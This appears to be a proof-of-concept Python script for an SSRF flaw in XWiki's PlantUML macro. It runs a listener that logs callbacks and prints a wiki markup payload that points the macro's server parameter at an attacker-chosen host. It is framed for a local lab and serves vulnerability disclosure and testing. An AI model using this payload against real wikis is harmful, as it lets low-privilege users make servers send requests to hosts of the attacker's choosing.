#!/usr/bin/env python3
"""Local callback proof for CVE-2026-42140 (PlantUML Macro SSRF)."""

import argparse
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer


class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        print(f"SSRF callback: GET {self.path}", flush=True)
        body = b'<svg xmlns="http://www.w3.org/2000/svg" width="1" height="1"/>'
        self.send_response(200)
        self.send_header("Content-Type", "image/svg+xml")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *_args):
        pass


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--callback-host", required=True,
                        help="host/IP reachable from the local XWiki container")
    parser.add_argument("--port", type=int, default=8765)
    args = parser.parse_args()
    if not 1 <= args.port <= 65535 or any(c in args.callback_host for c in '"<>\n\r'):
        parser.error("invalid callback host or port")
    with ThreadingHTTPServer(("0.0.0.0", args.port), Handler) as server:
        print("Paste this into an EDIT-only user's page on a local XWiki lab with PlantUML Macro 2.4.0:")
        print(f'{{{{plantuml server="http://{args.callback_host}:{args.port}" format="svg"}}}}')
        print("@startuml\nAlice -> Bob: test\n@enduml")
        print("{{/plantuml}}")
        print(f"Listening on port {args.port}. Save and view the page, then watch for a GET callback.", flush=True)
        try:
            server.serve_forever()
        except KeyboardInterrupt:
            pass


if __name__ == "__main__":
    main()
